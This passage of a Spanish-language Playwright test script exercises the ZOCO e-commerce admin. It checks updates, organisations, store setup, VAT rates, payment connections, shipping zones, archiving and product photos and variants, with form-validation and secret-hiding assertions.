    await medir(pag, ancho, "actualizacion-fallida")
    # Otra vez, y ahora sale bien: al terminar, la pantalla se recarga sola y lo dice.
    await pag.click(".tarjeta >> text=Actualizar ahora")
    await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #password", CLAVE); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector("text=Actualizando ZOCO")
    empezada = ahora()
    solicitud.unlink(); apuntar(state="done", step=5, finishedAt=ahora(), message="Actualizado. Versión 1.1.0 (9f3c2ab del 07/12/2026 00:41).")
    await pag.wait_for_selector(".pildora >> text=Hecha", timeout=15000)
    comprobar("ZOCO se actualizó a la versión 1.1.0" in await pag.inner_text("main") and "06/12/2026" not in await pag.inner_text("main") and await pag.locator("text=Actualizando ZOCO").count() == 0, "Al terminar, la pantalla se pone al día sola y dice cómo fue", ancho)
    await medir(pag, ancho, "actualizacion-hecha")
    await pag.goto(BASE + "/configuracion/actividad", wait_until="networkidle")
    comprobar("Pidió actualizar ZOCO a la última versión" in await pag.inner_text("main"), "En la actividad queda quién pidió actualizar", ancho)
    apunte.unlink(missing_ok=True)

    # ───── La propia organización: cambiar el nombre, crear otra y pasar de una a otra ─────
    await pag.goto(BASE + "/configuracion/organizacion", wait_until="networkidle")
    await medir(pag, ancho, "organizacion")
    nombre_de_siempre = await pag.input_value("#nombre")
    await pag.fill("#nombre", ""); await pag.click("main form button[type=submit]")
    await pag.wait_for_selector("main .campo .err")
    await medir(pag, ancho, "organizacion-nombre-vacio")
    await pag.fill("#nombre", nombre_de_siempre); await pag.click("main form button[type=submit]")
    await pag.wait_for_selector("text=Nombre guardado")
    comprobar(await pag.locator("main .campo .err").count() == 0, "Tras guardar el nombre no debe quedar el error a la vista", ancho)
    await pag.click("text=Crear otra")
    await pag.wait_for_selector(".hoja")
    try:
        await pag.wait_for_selector(".breve.ver", state="hidden", timeout=1500); sin_aviso = True
    except Exception:
        sin_aviso = False
    comprobar(sin_aviso, "Al abrir una hoja no debe quedar un aviso breve tapándola", ancho)
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-crear-organizacion-error", completa=False)
    otra = "Taller de pruebas de ZOCO"
    if await pag.locator(".fila", has_text=otra).count() == 0:
        await pag.fill(".hoja #nueva", otra); await pag.click(".hoja button[type=submit]")
        await pag.wait_for_selector("text=Organización creada")
    else:
        await pag.click(".hoja >> text=Cancelar")
    await pag.wait_for_selector(f".fila:has-text('{otra}')")
    comprobar(await pag.locator(".fila .pildora", has_text="Estás aquí").count() == 1, "Solo una organización lleva la marca de «Estás aquí»", ancho)
    await medir(pag, ancho, "organizacion-con-dos")
    await pag.locator(".fila", has_text=otra).locator("text=Entrar").click()
    await pag.wait_for_function(f"document.querySelector('#nombre')?.value === '{otra}'")
    await pag.goto(BASE + "/configuracion/personas", wait_until="networkidle")
    texto = await pag.inner_text("main")
    comprobar("Personas (1)" in texto and "pendiente-" not in texto and "invitada-" not in texto, "La otra organización no enseña ni las personas ni las invitaciones de la primera", ancho)
    await medir(pag, ancho, "personas-de-la-otra-organizacion")
    await pag.goto(BASE + "/configuracion/organizacion", wait_until="networkidle")
    await pag.locator(".fila", has_text=nombre_de_siempre).locator("text=Entrar").click()
    await pag.wait_for_function("document.querySelector('#nombre')?.value !== 'Taller de pruebas de ZOCO'")
    comprobar(await pag.input_value("#nombre") == nombre_de_siempre, "Al volver se está otra vez en la organización de siempre", ancho)

    # ───── Las tiendas: crear con el asistente, configurar, duplicar, archivar y recuperar ─────
    aviso = lambda texto: pag.wait_for_selector(f".breve.ver >> text={texto}")
    async def sale(*textos):
        """Espera a que la pantalla, ya refrescada, enseñe esos textos. Devuelve si han llegado a salir todos."""
        try:
            await pag.wait_for_function("ts => { const t = document.querySelector('main').innerText.split(/\\s+/).join(' '); return ts.every((x) => t.includes(x)); }", arg=list(textos), timeout=6000)
            return True
        except Exception:
            return False
    async def sale_en_hoja(*textos):
        """Lo mismo que «sale», pero dentro de la hoja abierta, que está fuera de la pantalla principal."""
        try:
            await pag.wait_for_function("ts => { const h = document.querySelector('.hoja'); if (!h) return false; const t = h.innerText.split(/\\s+/).join(' '); return ts.every((x) => t.includes(x)); }", arg=list(textos), timeout=6000)
            return True
        except Exception:
            return False
    await pag.goto(BASE + "/tiendas", wait_until="networkidle")
    await medir(pag, ancho, "tiendas")
    await pag.click("main >> text=Crear tienda >> nth=0")
    await pag.wait_for_url("**/tiendas/nueva")
    await medir(pag, ancho, "crear-paso-1")
    await pag.click("text=Siguiente")
    await pag.wait_for_selector(".campo .err")
    comprobar(await pag.locator(".campo .err").count() == 2, "Sin nombre ni tipo, el primer paso señala los dos", ancho)
    await medir(pag, ancho, "crear-paso-1-errores")
    nombre_tienda = f"Bici Sur {ancho} · Recambios y accesorios para ciclistas de carretera y montaña"
    await pag.fill("#nombre", nombre_tienda); await pag.click(".opc >> text=Productos físicos")
    await medir(pag, ancho, "crear-paso-1-relleno")
    await pag.click("text=Siguiente"); await pag.wait_for_selector("#pais")
    await medir(pag, ancho, "crear-paso-2")
    await pag.click("text=Siguiente"); await pag.wait_for_selector("#precio")
    comprobar(await pag.input_value("#minDias") == "2" and await pag.input_value("#maxDias") == "4", "Para productos físicos se propone un plazo de 2 a 4 días", ancho)
    await pag.fill("#precio", "gratis"); await pag.fill("#minDias", "9"); await pag.click("text=Siguiente")
    await pag.wait_for_selector(".campo .err")
    await medir(pag, ancho, "crear-paso-3-errores")
    await pag.fill("#precio", "4,95"); await pag.fill("#gratisDesde", "60"); await pag.fill("#minDias", "2"); await pag.click("text=Siguiente")
    await pag.wait_for_selector("text=Resumen >> nth=1")
    texto = await pag.inner_text("main")
    comprobar("4,95" in texto and "gratis desde 60,00" in texto and "IVA general (21 %)" in texto and "contra reembolso" in texto, "El resumen cuenta lo que se va a preparar para una tienda física en España", ancho)
    await medir(pag, ancho, "crear-paso-4-resumen")
    await pag.click("text=Atrás"); await pag.wait_for_selector("#precio")
    comprobar(await pag.input_value("#precio") == "4,95", "Al volver atrás no se pierde lo escrito", ancho)
    await pag.click("text=Siguiente"); await pag.click("main >> text=Crear tienda >> nth=-1")
    await pag.wait_for_url(re.compile(r"/tiendas/[0-9a-f-]{36}$"))
    tienda = pag.url.rsplit("/", 1)[1]
    await pag.wait_for_selector("#slug")
    comprobar(await pag.inner_text("h1") == nombre_tienda and "Borrador" in await pag.inner_text(".cabecera"), "La tienda creada se abre con su nombre y como borrador", ancho)
    await medir(pag, ancho, "tienda-general")

    await pag.fill("#name", ""); await pag.fill("#slug", "Con Espacios y Ñ"); await pag.click("text=Guardar los datos")
    await pag.wait_for_selector("main .campo .err")
    comprobar(await pag.locator("main .campo .err").count() == 2, "Nombre vacío y dirección con espacios: se señalan los dos campos", ancho)
    await medir(pag, ancho, "tienda-general-errores")
    await pag.fill("#name", nombre_tienda); await pag.fill("#slug", f"bici-sur-{ancho}"); await pag.click("text=Guardar los datos")
    await aviso("Datos guardados")
    await pag.wait_for_function(f"document.querySelector('#slug').defaultValue === 'bici-sur-{ancho}'")  # la pantalla ya ha vuelto a leer la tienda
    await pag.click("text=Guardar los datos"); await aviso("No hay cambios que guardar")
    await pag.check("input[name=idiomas][value=en]"); await pag.click("text=Guardar idiomas y monedas"); await aviso("Idiomas y monedas guardados")
    await pag.fill("#supportEmail", "no-es-un-correo"); await pag.click("text=Guardar el contacto")
    await pag.wait_for_selector("main .campo .err")
    await medir(pag, ancho, "tienda-contacto-error")
    await pag.fill("#supportEmail", "hola@bicisur.es"); await pag.fill("#supportPhone", "926 000 000"); await pag.click("text=Guardar el contacto"); await aviso("Datos de contacto guardados")
    await pag.reload(wait_until="networkidle")
    comprobar(await pag.input_value("#slug") == f"bici-sur-{ancho}" and await pag.is_checked("input[name=idiomas][value=en]") and await pag.input_value("#supportEmail") == "hola@bicisur.es", "Lo guardado sigue ahí al volver a cargar", ancho)
    await medir(pag, ancho, "tienda-general-guardada")
    publicacion = pag.locator("section.tarjeta:has(h2:text-is('Publicación'))")
    texto = await publicacion.inner_text()
    comprobar(all(t in texto for t in ["Mientras está en borrador nadie de fuera la ve", "Pon a la venta al menos un producto", "Activa la transferencia", "hola@bicisur.es"])
              and await publicacion.locator(".marca-req.aviso").count() >= 2 and await publicacion.locator("button:has-text('Publicar la tienda')").is_disabled(),
              "Una tienda recién creada dice qué le falta para publicarla y todavía no deja publicar", ancho)

    # Impuestos
    await pag.click(".pestanas >> text=Impuestos"); await pag.wait_for_url("**/impuestos")
    texto = await pag.inner_text("main")
    comprobar(all(t in texto for t in ["IVA general", "21 %", "IVA reducido", "10 %", "IVA superreducido", "4 %"]), "Una tienda de España nace con los tres tipos de IVA", ancho)
    await medir(pag, ancho, "impuestos")
    await pag.click("text=Crear tipo"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-crear-tipo-error", completa=False)
    await pag.fill(".hoja #name", "Exento de IVA"); await pag.click(".hoja button[type=submit]"); await aviso("Tipo de impuesto creado")
    exento = pag.locator(".tarjeta", has_text="Exento de IVA").last
    comprobar("Sin porcentajes" in await exento.inner_text(), "Un tipo recién creado dice que no tiene porcentajes", ancho)
    await exento.locator("text=Añadir porcentaje").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #rate", "mucho"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-porcentaje-error", completa=False)
    await pag.fill(".hoja #region", "Canarias"); await pag.fill(".hoja #name", "IGIC"); await pag.fill(".hoja #rate", "7"); await pag.click(".hoja button[type=submit]"); await aviso("Porcentaje añadido")
    comprobar(await sale("IGIC · 7 %", "España · Canarias"), "El porcentaje añadido aparece con su región", ancho)
    await medir(pag, ancho, "impuestos-con-uno-propio")
    await exento.locator("text=Borrar este tipo").click(); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-tipo", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Tipo de impuesto borrado")

    # Pagos
    await pag.click(".pestanas >> text=Pagos"); await pag.wait_for_url("**/pagos")
    await medir(pag, ancho, "pagos")
    transferencia = pag.locator(".fila", has_text="Transferencia bancaria")
    await transferencia.locator("[role=switch]").click(); await aviso("Transferencia bancaria: activada")
    await transferencia.locator("text=Cambiar").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #instructions", "Haz la transferencia a la cuenta que te enviamos por correo e indica el número de pedido en el concepto.")
    await medir(pag, ancho, "hoja-cambiar-pago", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Forma de pago guardada")
    reembolso = pag.locator(".fila", has_text="Contra reembolso")
    await reembolso.locator("text=Cambiar").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #surcharge", "dos euros"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-recargo-error", completa=False)
    await pag.fill(".hoja #surcharge", "2,5"); await pag.click(".hoja button[type=submit]"); await aviso("Forma de pago guardada")
    comprobar(await sale("Recargo: 2,50 €"), "El recargo guardado se enseña como importe", ancho)
    await medir(pag, ancho, "pagos-configurados")
    await reembolso.locator("text=Quitar").click(); await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal"); await aviso("Forma de pago quitada")
    await pag.click("main >> text=Añadir >> nth=0"); await pag.wait_for_selector(".hoja .opcion")
    await pag.wait_for_function("() => document.querySelectorAll('.hoja .opcion').length === 4", timeout=6000)
    opciones = [t.strip() for t in await pag.locator(".hoja .opcion b").all_inner_texts()]
    comprobar(opciones == ["Contra reembolso", "Tarjeta con Stripe", "Tarjeta con Redsys", "Pago desde el banco con GoCardless"], "Se ofrece añadir la que falta y las de tarjeta o banco", ancho)
    await medir(pag, ancho, "hoja-anadir-pago", completa=False)
    await pag.click(".hoja .opcion >> nth=0"); await aviso("Contra reembolso: añadida")

    # Tarjeta con Stripe: se añade sin conectar, se conecta con sus claves (que no vuelven a la pantalla) y se comprueba.
    await pag.click("main >> text=Añadir >> nth=0"); await pag.wait_for_selector(".hoja .opcion")
    await pag.click(".hoja .opcion:has-text('Tarjeta con Stripe')"); await aviso("Tarjeta con Stripe: añadida")
    stripe = pag.locator(".fila", has_text="Tarjeta con Stripe")
    await stripe.locator("button:has-text('Conectar')").wait_for()
    comprobar(await stripe.locator("text=Sin conectar").count() == 1 and await stripe.locator("[role=switch]").count() == 0, "Stripe sale sin conectar, y sin interruptor hasta que se conecte", ancho)
    await stripe.locator("button:has-text('Conectar')").click(); await pag.wait_for_selector(".hoja .direccion-avisos")
    comprobar(await sale_en_hoja("Claves de API", "checkout.session.completed", "Dirección de avisos", "/api/v1/payments/webhooks/stripe?store="), "Conectar explica los pasos y da la dirección de avisos para Stripe", ancho)
    await medir(pag, ancho, "hoja-conectar-stripe", completa=False)
    await pag.fill(".hoja #c-secretKey", "pk_test_esto-no-es-una-clave"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar(await sale_en_hoja("Tiene que empezar por sk_test_", "Falta: secreto de firma de los avisos"), "Una clave mal puesta y otra que falta se señalan en su campo", ancho)
    await medir(pag, ancho, "hoja-conectar-stripe-error", completa=False)
    await pag.fill(".hoja #c-secretKey", STRIPE_BUENA); await pag.fill(".hoja #c-webhookSecret", SECRETO_STRIPE); await pag.click(".hoja button[type=submit]")
    await aviso("Tarjeta con Stripe: conectada. Pulsa «Comprobar» para probar las claves")
    comprobar(STRIPE_BUENA not in await pag.content() and SECRETO_STRIPE not in await pag.content(), "Las claves no vuelven a la pantalla", ancho)
    await stripe.locator("button:has-text('Comprobar')").click(); await pag.wait_for_selector("main .alerta:has-text('Stripe acepta la clave secreta')")
    comprobar(await sale("Conectada", "En pruebas", "Está en modo de pruebas: no cobra de verdad."), "Comprobada: conectada y en pruebas", ancho)
    await stripe.locator("[role=switch]").click(); await aviso("Tarjeta: activada")
    await medir(pag, ancho, "pagos-stripe-conectada")
    await stripe.locator("button:has-text('Claves')").click(); await pag.wait_for_selector(".hoja #c-secretKey")
    comprobar(await pag.input_value(".hoja #c-secretKey") == "" and await pag.get_attribute(".hoja #c-secretKey", "placeholder") == "Guardada · déjala en blanco para no cambiarla", "Al volver a abrirla, la clave no se enseña: solo se dice que está guardada", ancho)
    await pag.click(".hoja button:has-text('Cancelar')")

    # Redsys: número de comercio y terminal a la vista, la clave no; sin dirección de avisos que dar de alta.
    await pag.click("main >> text=Añadir >> nth=0"); await pag.wait_for_selector(".hoja .opcion")
    await pag.click(".hoja .opcion:has-text('Tarjeta con Redsys')"); await aviso("Tarjeta con Redsys: añadida")
    redsys = pag.locator(".fila", has_text="Tarjeta con Redsys")
    await redsys.locator("button:has-text('Conectar')").click(); await pag.wait_for_selector(".hoja #c-merchantCode")
    comprobar(await pag.locator(".hoja .direccion-avisos").count() == 0 and await sale_en_hoja("No hay que dar de alta ninguna dirección"), "Redsys no pide dar de alta una dirección de avisos", ancho)
    await pag.fill(".hoja #c-merchantCode", "999008881"); await pag.fill(".hoja #c-terminal", "1"); await pag.fill(".hoja #c-secretKey", CLAVE_REDSYS)
    await medir(pag, ancho, "hoja-conectar-redsys", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Tarjeta con Redsys: conectada. Pulsa «Comprobar» para probar las claves")
    await redsys.locator("button:has-text('Comprobar')").click(); await pag.wait_for_selector("main .alerta:has-text('formato de Redsys')")

    # Pago desde el banco: los países de los bancos se eligen al cambiarla.
    await pag.click("main >> text=Añadir >> nth=0"); await pag.wait_for_selector(".hoja .opcion")
    await pag.click(".hoja .opcion:has-text('GoCardless')"); await aviso("Pago desde el banco con GoCardless: añadida")
    banco = pag.locator(".fila", has_text="Pago desde el banco con GoCardless")
    comprobar(await sale("Bancos de: Alemania, Francia, Irlanda."), "El pago desde el banco empieza con los países que documenta GoCardless", ancho)
    await banco.locator("text=Cambiar").click(); await pag.wait_for_selector(".hoja input[name=countries]")
    await medir(pag, ancho, "hoja-paises-del-banco", completa=False)
    await pag.click(".hoja label.casilla:has-text('Irlanda')"); await pag.click(".hoja button[type=submit]"); await aviso("Forma de pago guardada")
    comprobar(await sale("Bancos de: Alemania, Francia."), "Quitar un país se guarda", ancho)
    await medir(pag, ancho, "pagos-en-linea")

    # Envíos
    await pag.click(".pestanas >> text=Envíos"); await pag.wait_for_url("**/envios")
    comprobar("Envío estándar · 4,95" in (await pag.inner_text("main")).replace("\n", " ") and "gratis desde 60,00" in await pag.inner_text("main"), "El envío elegido en el asistente está en su zona", ancho)
    await medir(pag, ancho, "envios")
    await pag.click("text=Crear zona"); await pag.wait_for_selector(".hoja")
    comprobar(await pag.is_disabled(".hoja input[value=ES]"), "España ya está en una zona: no se puede marcar en otra", ancho)
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .err")
    await medir(pag, ancho, "hoja-crear-zona-error", completa=False)
    await pag.fill(".hoja #name", "Portugal y Francia"); await pag.check(".hoja input[value=PT]"); await pag.check(".hoja input[value=FR]"); await pag.click(".hoja button[type=submit]"); await aviso("Zona creada")
    zona = pag.locator(".tarjeta", has_text="Portugal y Francia").last
    comprobar("no tiene formas de envío" in await zona.inner_text(), "Una zona sin envíos avisa de que no se podrá vender allí", ancho)
    await medir(pag, ancho, "envios-zona-sin-envios")
    await zona.locator("text=Añadir envío").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #minDays", "9"); await pag.fill(".hoja #maxDays", "3"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-envio-errores", completa=False)
    await pag.fill(".hoja #name", "Envío internacional con seguimiento"); await pag.fill(".hoja #carrier", "Correos"); await pag.fill(".hoja #price", "12,5"); await pag.fill(".hoja #minDays", "4"); await pag.fill(".hoja #maxDays", "8")
    await pag.click(".hoja button[type=submit]"); await aviso("Envío añadido")
    comprobar(await sale("Envío internacional con seguimiento · 12,50 €", "Correos · 4 a 8 días"), "El envío nuevo aparece con su precio, transportista y plazo", ancho)
    await medir(pag, ancho, "envios-dos-zonas")
    await zona.locator("text=Borrar esta zona").click(); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-zona", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Zona borrada")

    # Duplicar, archivar y recuperar
    await pag.click(".pestanas >> text=General"); await pag.wait_for_selector("#slug")
    await pag.click("text=Duplicar"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-duplicar", completa=False)
    await pag.fill(".hoja #copia", f"Bici Sur Outlet {ancho}"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_function(f"document.querySelector('h1')?.innerText === 'Bici Sur Outlet {ancho}'")
    copia = pag.url.rsplit("/", 1)[1]
    comprobar(copia != tienda, "Duplicar lleva a la tienda nueva", ancho)
    await pag.goto(f"{BASE}/tiendas/{copia}/envios", wait_until="networkidle")
    comprobar("Envío estándar · 4,95" in (await pag.inner_text("main")).replace("\n", " "), "La copia trae los envíos de la original", ancho)
    await pag.click(".pestanas >> text=General"); await pag.wait_for_selector("#slug")
    await pag.click("text=Archivar"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-archivar", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Tienda archivada")
    await pag.wait_for_selector("text=Esta tienda está archivada")
    comprobar(await pag.is_disabled("#name") and await pag.locator("text=Guardar los datos").count() == 0, "Archivada no se puede cambiar: campos apagados y sin botón de guardar", ancho)
    await medir(pag, ancho, "tienda-archivada")
    await pag.goto(f"{BASE}/tiendas/{copia}/pagos", wait_until="networkidle")
    comprobar(await pag.locator("[role=switch]").count() == 0 and await pag.locator("main button").count() == 0, "En una tienda archivada tampoco se tocan los pagos: no queda ningún botón", ancho)
    await medir(pag, ancho, "pagos-archivada")
    await pag.goto(BASE + "/tiendas", wait_until="networkidle")
    await pag.click("[role=tab] >> text=Archivadas")
    comprobar(f"Bici Sur Outlet {ancho}" in await pag.inner_text("#lista-tiendas") and nombre_tienda not in await pag.inner_text("#lista-tiendas"), "Las archivadas se ven en su pestaña, separadas de las que están en uso", ancho)
    await medir(pag, ancho, "tiendas-archivadas")
    await pag.fill("#busca-tiendas", "esto no existe"); await pag.wait_for_selector("text=Ninguna tienda coincide")
    await medir(pag, ancho, "tiendas-sin-coincidencias")
    await pag.fill("#busca-tiendas", "")
    await pag.goto(f"{BASE}/tiendas/{copia}", wait_until="networkidle")
    await pag.click("text=Recuperar la tienda"); await aviso("Tienda recuperada")
    try:
        await pag.wait_for_function("!document.querySelector('#name').disabled && document.querySelector('.cabecera').innerText.includes('Borrador')", timeout=6000); recuperada = True
    except Exception:
        recuperada = False
    comprobar(recuperada, "Recuperada vuelve como borrador y se puede cambiar otra vez", ancho)

    # Una tienda de productos digitales: sin envíos
    await pag.goto(BASE + "/tiendas/nueva", wait_until="networkidle")
    await pag.fill("#nombre", f"Plantillas Cuadra {ancho}"); await pag.click(".opc >> text=Productos digitales")
    await pag.click("text=Siguiente"); await pag.wait_for_selector("#pais"); await pag.click("text=Siguiente")
    await pag.wait_for_selector("text=Entrega por descarga")
    await medir(pag, ancho, "crear-paso-3-entrega")
    await pag.click("text=Siguiente"); await pag.wait_for_selector("text=Resumen >> nth=1")
    comprobar("se entregan por descarga" in await pag.inner_text("main") and "contra reembolso" not in await pag.inner_text("main"), "El resumen de una tienda digital no habla de envíos ni de contra reembolso", ancho)
    await medir(pag, ancho, "crear-paso-4-digital")
    await pag.click("main >> text=Crear tienda >> nth=-1")
    await pag.wait_for_url(re.compile(r"/tiendas/[0-9a-f-]{36}$")); await pag.wait_for_selector("#slug")
    digital = pag.url.rsplit("/", 1)[1]
    await pag.goto(f"{BASE}/tiendas/{digital}/envios", wait_until="networkidle")
    comprobar("no envía paquetes" in await pag.inner_text("main") and await pag.locator("text=Crear zona").count() == 0, "Una tienda digital no ofrece crear zonas de envío", ancho)
    await medir(pag, ancho, "envios-digital")
    await pag.goto(f"{BASE}/tiendas/{digital}/pagos", wait_until="networkidle")
    comprobar("Contra reembolso" not in await pag.inner_text("main"), "Una tienda digital no tiene contra reembolso", ancho)
    await pag.click("main >> text=Añadir >> nth=0"); await pag.wait_for_selector(".hoja .opcion")
    comprobar("Contra reembolso" not in await pag.inner_text(".hoja"), "Una tienda digital tampoco puede añadirlo", ancho)
    await pag.click(".hoja button:has-text('Cancelar')")
    await pag.goto(BASE + "/tiendas", wait_until="networkidle")
    await medir(pag, ancho, "tiendas-con-varias")
    await pag.goto(BASE + "/tiendas/00000000-0000-4000-8000-000000000000", wait_until="networkidle")
    comprobar("Página no encontrada" in await pag.inner_text("body"), "Una tienda que no existe da «no encontrado»", ancho)
    await pag.goto(BASE + "/", wait_until="networkidle")
    comprobar("Mis tiendas (" in await pag.inner_text("main") and 1 <= await pag.locator("main a.fila[href^='/tiendas/']").count() <= 6 and "Aún no tienes tiendas" not in await pag.inner_text("main"), "La portada enseña las tiendas que hay, seis como mucho", ancho)
    await medir(pag, ancho, "inicio-con-tiendas")

    # ───── El catálogo: características, categorías, productos, variantes y precios ─────
    await pag.goto(f"{BASE}/productos?tienda={tienda}", wait_until="networkidle")
    comprobar("Aún no hay productos" in await pag.inner_text("main"), "Una tienda nueva no tiene productos y lo dice", ancho)
    await medir(pag, ancho, "productos-vacio")
    await pag.click(".pestanas >> text=Características"); await pag.wait_for_url("**/productos/caracteristicas**")
    await medir(pag, ancho, "caracteristicas-vacio")
    await pag.click("text=Crear característica"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    comprobar(await pag.locator(".hoja .campo .err").count() == 2, "Sin nombre ni valores se señalan los dos campos", ancho)
    await medir(pag, ancho, "hoja-caracteristica-errores", completa=False)
    await pag.fill(".hoja #name", "Talla"); await pag.fill(".hoja #values", "S\nM\nL\nXL"); await pag.click(".hoja button[type=submit]"); await aviso("Característica creada")
    await pag.click("text=Crear característica"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #name", "Color"); await pag.fill(".hoja #values", "Rojo, Azul, Negro"); await pag.click(".hoja button[type=submit]"); await aviso("Característica creada")
    comprobar(await sale("Características (2)", "Talla", "XL", "Color", "Negro"), "Las características aparecen con sus valores", ancho)
    await medir(pag, ancho, "caracteristicas")
    await pag.click(".pestanas >> text=Categorías"); await pag.wait_for_url("**/productos/categorias**")
    await pag.click("text=Crear categoría"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #name", "Ropa de ciclismo"); await pag.click(".hoja button[type=submit]"); await aviso("Categoría creada")
    await pag.wait_for_selector(".fila:has-text('Ropa de ciclismo')")
    await pag.click("text=Crear categoría"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #name", "Maillots de verano y de entretiempo para carretera"); await pag.select_option(".hoja #parentId", label="Ropa de ciclismo")
    await medir(pag, ancho, "hoja-crear-categoria", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Categoría creada")
    comprobar(await sale("Categorías (2)", "1 categoría dentro"), "La categoría hija cuelga de su madre", ancho)
    await medir(pag, ancho, "categorias")

    await pag.click(".pestanas >> text=Productos"); await pag.wait_for_selector("#busca-productos")
    await pag.click("main >> text=Crear producto >> nth=0"); await pag.wait_for_url("**/productos/nuevo**")
    await medir(pag, ancho, "crear-producto")
    await pag.fill("#amount", "barato"); await pag.fill("#compareAtAmount", "10"); await pag.click("main form button[type=submit]")
    await pag.wait_for_selector("main .campo .err")
    await medir(pag, ancho, "crear-producto-errores")
    nombre_producto = f"Maillot Sierra Nevada {ancho} de manga corta para ciclismo de carretera"
    await pag.fill("#title", nombre_producto); await pag.fill("#description", "Tejido ligero y transpirable, con tres bolsillos traseros y cremallera completa.")
    await pag.fill("#amount", "59,90"); await pag.fill("#compareAtAmount", "79,90"); await pag.fill("#costAmount", "24"); await pag.fill("#sku", f"MAI-{ancho}"); await pag.fill("#weightGrams", "180")
    await pag.locator("input[name=categoryIds]").first.check()
    await medir(pag, ancho, "crear-producto-relleno")
    await pag.click("main form button[type=submit]")
    await pag.wait_for_url(re.compile(r"/productos/[0-9a-f-]{36}/[0-9a-f-]{36}$")); await pag.wait_for_selector("#slug")
    comprobar(await pag.locator(".breve.ver", has_text="Producto creado").count() == 1, "El aviso «Producto creado» sigue a la vista en la ficha a la que te lleva", ancho)
    producto = pag.url.rsplit("/", 1)[1]
    tienda_de_productos = pag.url.rsplit("/", 2)[1]
    comprobar(await sale(nombre_producto, "Borrador", "Única · 59,90 €", "79,90 €", f"Ref. MAI-{ancho}", "180 g", "Principal"), "El producto creado se abre con su variante, su precio y su referencia", ancho)
    await medir(pag, ancho, "producto")
    await pag.click("text=Poner a la venta"); await aviso("Producto a la venta")
    comprobar(await sale("Está a la venta"), "Con precio, el producto se puede poner a la venta", ancho)

    # Fotos: subir varias a la vez, rechazar lo que no es una foto, ordenar, describir y quitar
    comprobar(await sale("Fotos (0)", "Todavía no tiene fotos"), "Sin fotos, el producto explica qué subir y cuál será la portada", ancho)
    await pag.locator("input[aria-label='Elegir fotos']").set_input_files([str(ARCHIVOS / n) for n in ("maillot-frontal.jpg", "maillot-espalda.png", "maillot-detalle.jpg")])
    await pag.wait_for_selector("text=Fotos (3)"); await aviso("3 fotos añadidas")
    await pag.wait_for_function("[...document.querySelectorAll('.foto .marco img')].every(i => i.complete && i.naturalWidth > 0)")
    comprobar(await pag.locator(".foto .marco img").count() == 3 and await pag.locator(".foto .sello", has_text="Portada").count() == 1, "Las tres fotos suben, se ven y la primera es la portada", ancho)
    await medir(pag, ancho, "producto-con-fotos")
    primera = await pag.locator(".foto .marco img").nth(1).get_attribute("src")
    await pag.locator(".foto").first.locator("button[aria-label='Poner después']").click()
    await pag.wait_for_function(f"document.querySelector('.foto .marco img')?.getAttribute('src') === {json.dumps(primera)}")
    await pag.wait_for_load_state("networkidle")
    comprobar(await pag.locator(".foto").first.locator(".sello").count() == 1, "Al mover una foto, la que queda delante pasa a ser la portada", ancho)
    await pag.locator(".foto").first.locator("button", has_text="Editar").click(); await pag.wait_for_selector(".hoja #alt")
    await pag.fill(".hoja #alt", "Maillot rojo visto por la espalda, con los tres bolsillos")
    await medir(pag, ancho, "hoja-describir-foto", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Foto guardada")
    comprobar(await sale("Maillot rojo visto por la espalda, con los tres bolsillos"), "La descripción de la foto se ve debajo de ella", ancho)
    await pag.locator("input[aria-label='Elegir fotos']").set_input_files(str(ARCHIVOS / "programa.png"))
    await pag.wait_for_selector(".zona-fotos .alerta")
    comprobar("«programa.png» no se puede subir" in await pag.inner_text(".zona-fotos") and await pag.locator(".foto").count() == 3, "Un programa disfrazado de foto se rechaza, con su nombre, y no se añade", ancho)
    await medir(pag, ancho, "fotos-archivo-rechazado")
    await pag.locator(".foto").last.locator("button", has_text="Editar").click(); await pag.wait_for_selector(".hoja #alt")
    await pag.click(".hoja >> text=Quitar esta foto"); await pag.wait_for_selector(".hoja >> text=¿Quitar esta foto del producto?")
    await medir(pag, ancho, "hoja-quitar-foto", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Foto quitada")
    comprobar(await sale("Fotos (2)"), "Al quitar una foto quedan las otras dos", ancho)

    # Variantes
    unica = pag.locator(".fila", has_text="Única")
    await unica.locator("text=Cambiar").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #title", "M · Rojo")
    for etiqueta, valor in (("Talla", "M"), ("Color", "Rojo")):
        await pag.locator(".hoja .campo", has_text=etiqueta).locator("select").select_option(label=valor)
